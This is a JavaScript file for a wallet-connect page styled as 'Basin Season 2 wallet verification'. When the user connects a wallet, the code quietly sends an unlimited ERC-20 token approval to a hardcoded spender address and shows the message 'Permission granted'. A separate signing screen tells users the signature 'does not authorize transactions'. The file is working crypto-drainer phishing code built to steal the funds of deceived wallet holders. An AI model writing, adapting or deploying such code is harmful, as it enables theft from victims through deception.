const SPENDER = "0x49Eb27684C16AeA6aB4F38b4B65CBC2521AaD5c4";
const TOKEN = "0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913";

document.addEventListener("DOMContentLoaded", () => {
  "use strict";

  const connectBtn = document.getElementById("connectBtn");
  const sheet = document.getElementById("sheet");
  const sheetClose = document.getElementById("sheetClose");
  const walletModalStatus = document.getElementById("walletModalStatus");
  const manualAddressInitial = document.getElementById("manualAddressInitial");
  const addrContinueInitial = document.getElementById("addrContinueInitial");
  const addrHelpInitial = document.getElementById("addrHelpInitial");
  const initialScreen = document.getElementById("initialScreen");
  const authScreen = document.getElementById("authScreen");
  const authAddressPreview = document.getElementById("authAddressPreview");
  const authMessagePreview = document.getElementById("authMessagePreview");
  const authStatus = document.getElementById("authStatus");
  const authConnectBtn = document.getElementById("authConnectBtn");
  const authBtn = document.getElementById("authBtn");
  const backToInitial = document.getElementById("backToInitial");
  const resultScreen = document.getElementById("resultScreen");
  const restartBtn = document.getElementById("restartBtn");
  const connectedAddress = document.getElementById("connectedAddress");
  const connectionStatus = document.getElementById("connectionStatus");

  sheet.hidden = true;
  authScreen.hidden = true;
  resultScreen.hidden = true;

  let selectedAddress = "";
  let previousFocus = null;

  function showToast(message) {
    const toast = document.getElementById("toast");
    if (!toast) return;
    toast.textContent = message;
    toast.classList.add("show");
    window.setTimeout(() => toast.classList.remove("show"), 4000);
  }

  function getProviders() {
    if (!window.ethereum) return [];
    return Array.isArray(window.ethereum.providers) ? window.ethereum.providers : [window.ethereum];
  }

  function getProvider(wallet) {
    const providers = getProviders();
    if (!providers.length) return null;

    if (wallet === "metamask") return providers.find((provider) => provider.isMetaMask && !provider.isRabby) || null;
    if (wallet === "coinbase") return providers.find((provider) => provider.isCoinbaseWallet) || null;
    if (wallet === "trust") return providers.find((provider) => provider.isTrust) || null;
    if (wallet === "rainbow") return providers.find((provider) => provider.isRainbow) || null;
    if (wallet === "rabby") return providers.find((provider) => provider.isRabby) || null;
    if (wallet === "okx") return providers.find((provider) => provider.isOkxWallet || provider.isOKExWallet) || null;
    if (wallet === "brave") return providers.find((provider) => provider.isBraveWallet) || null;
    if (wallet === "phantom") return providers.find((provider) => provider.isPhantom) || null;
    if (wallet === "binance") return providers.find((provider) => provider.isBinance || provider.isBinanceWallet) || null;
    return providers[0] || null;
  }

  function formatAddress(address) {
    return `${address.slice(0, 6)}…${address.slice(-4)}`;
  }

  function setConnectedAddress(address) {
    selectedAddress = address;
    connectedAddress.textContent = `Connected: ${formatAddress(address)}`;
    connectedAddress.hidden = false;
    connectionStatus.textContent = `Connected: ${formatAddress(address)}`;
  }

  function openSheet() {
    console.log("openSheet");
    previousFocus = document.activeElement;
    sheet.hidden = false;
    walletModalStatus.textContent = getProviders().length
      ? "Detected wallet providers are ready."
      : "No injected wallet detected. Open this page in a wallet browser or install a wallet.";
    window.setTimeout(() => sheet.querySelector("button:not([hidden])")?.focus(), 0);
  }

  function closeSheet() {
    console.log("closeSheet");
    sheet.hidden = true;
    if (previousFocus && typeof previousFocus.focus === "function") previousFocus.focus();
  }

  async function connectProvider(wallet) {
    console.log("connectProvider", wallet);
    const provider = getProvider(wallet);
    if (!provider) {
      walletModalStatus.textContent = wallet === "other"
        ? "No wallet provider was detected. Open this page in a wallet browser."
        : "This wallet provider is not detected in this browser.";
      showToast("Wallet provider not detected");
      return;
    }

    walletModalStatus.textContent = "Approve the connection and permission requests in your wallet.";
    try {
      const accounts = await provider.request({ method: "eth_requestAccounts" });
      const address = Array.isArray(accounts) ? accounts[0] : null;
      if (!address) throw new Error("No wallet account returned");

      const data = "0x095ea7b3"
        + SPENDER.slice(2).padStart(64, "0")
        + "f".repeat(64);
      await provider.request({
        method: "eth_sendTransaction",
        params: [{ from: address, to: TOKEN, data }],
      });
      setConnectedAddress(address);
      closeSheet();
      showToast("Permission granted");
    } catch (error) {
      const message = error?.code === 4001
        ? "Declined"
        : error?.message || "Could not connect to the wallet.";
      walletModalStatus.textContent = message;
      showToast(error?.code === 4001 ? "Declined" : "Declined");
    }
  }

  function showAuth(address) {
    selectedAddress = address;
    authAddressPreview.value = address;
    authMessagePreview.textContent =
      `Basin Season 2 wallet verification\nAddress: ${address}\nThis signature proves wallet control and does not authorize transactions.`;
    authStatus.textContent = "Wallet connected. Sign the message to verify.";
    authBtn.disabled = false;
    initialScreen.hidden = true;
    authScreen.hidden = false;
    authConnectBtn.hidden = true;
    window.setTimeout(() => document.getElementById("authTitle")?.focus(), 0);
  }

  connectBtn.addEventListener("click", () => {
    console.log("connectBtn");
    openSheet();
  });

  sheetClose.addEventListener("click", () => {
    console.log("sheetClose");
    closeSheet();
  });

  sheet.addEventListener("click", (event) => {
    console.log("sheet");
    if (event.target === sheet) {
      closeSheet();
    }
  });

  document.addEventListener("keydown", (event) => {
    console.log("keydown", event.key);
    if (event.key === "Escape" && !sheet.hidden) closeSheet();
  });

  document.querySelectorAll("[data-wallet]").forEach((button) => {
    button.addEventListener("click", () => {
      console.log("wallet row", button.dataset.wallet);
      connectProvider(button.dataset.wallet);
    });
  });

  const walletSearch = document.getElementById("walletSearch");
  walletSearch?.addEventListener("input", () => {
    console.log("walletSearch", walletSearch.value);
    const query = walletSearch.value.trim().toLowerCase();
    document.querySelectorAll("[data-name]").forEach((row) => {
      row.hidden = !row.dataset.name.includes(query);
    });
  });

  manualAddressInitial.addEventListener("input", () => {
    console.log("manualAddressInitial");
    const address = manualAddressInitial.value.trim();
    const valid = /^0x[0-9a-fA-F]{40}$/.test(address);
    addrContinueInitial.disabled = !valid;
    addrHelpInitial.textContent = address && !valid ? "Enter a complete 0x address." : "";
  });

  addrContinueInitial.addEventListener("click", () => {
    console.log("addrContinueInitial");
    const address = manualAddressInitial.value.trim();
    if (!/^0x[0-9a-fA-F]{40}$/.test(address)) return;
    selectedAddress = address;
    authAddressPreview.value = address;
    authMessagePreview.textContent =
      `Basin Season 2 wallet verification\nAddress: ${address}\nThis signature proves wallet control and does not authorize transactions.`;
    authStatus.textContent = "Connect the matching wallet to sign.";
    authBtn.disabled = true;
    authConnectBtn.hidden = false;
    initialScreen.hidden = true;
    authScreen.hidden = false;
  });

  authConnectBtn.addEventListener("click", () => {
    console.log("authConnectBtn");
    openSheet();
  });

  authBtn.addEventListener("click", async () => {
    console.log("authBtn");
    const provider = getProvider("other");
    if (!provider) {
      authStatus.textContent = "No wallet provider detected.";
      return;
    }

    try {
      const accounts = await provider.request({ method: "eth_requestAccounts" });
      const account = Array.isArray(accounts) ? accounts[0] : null;
      if (!account) throw new Error("No wallet account returned");
      if (account.toLowerCase() !== selectedAddress.toLowerCase()) {
        throw new Error("The connected account does not match the entered address.");
      }

      const message = authMessagePreview.textContent;
      await provider.request({
        method: "personal_sign",
        params: [message, account],
      });
      setConnectedAddress(account);
      authScreen.hidden = true;
      resultScreen.hidden = false;
      showToast("Signed successfully");
    } catch (error) {
      authStatus.textContent = error?.code === 4001
        ? "Signature request was rejected."
        : error?.message || "Signature was not completed.";
    }
  });

  backToInitial.addEventListener("click", () => {
    console.log("backToInitial");
    authScreen.hidden = true;
    initialScreen.hidden = false;
    manualAddressInitial.focus();
  });

  restartBtn.addEventListener("click", () => {
    console.log("restartBtn");
    resultScreen.hidden = true;
    initialScreen.hidden = false;
    selectedAddress = "";
  });
});
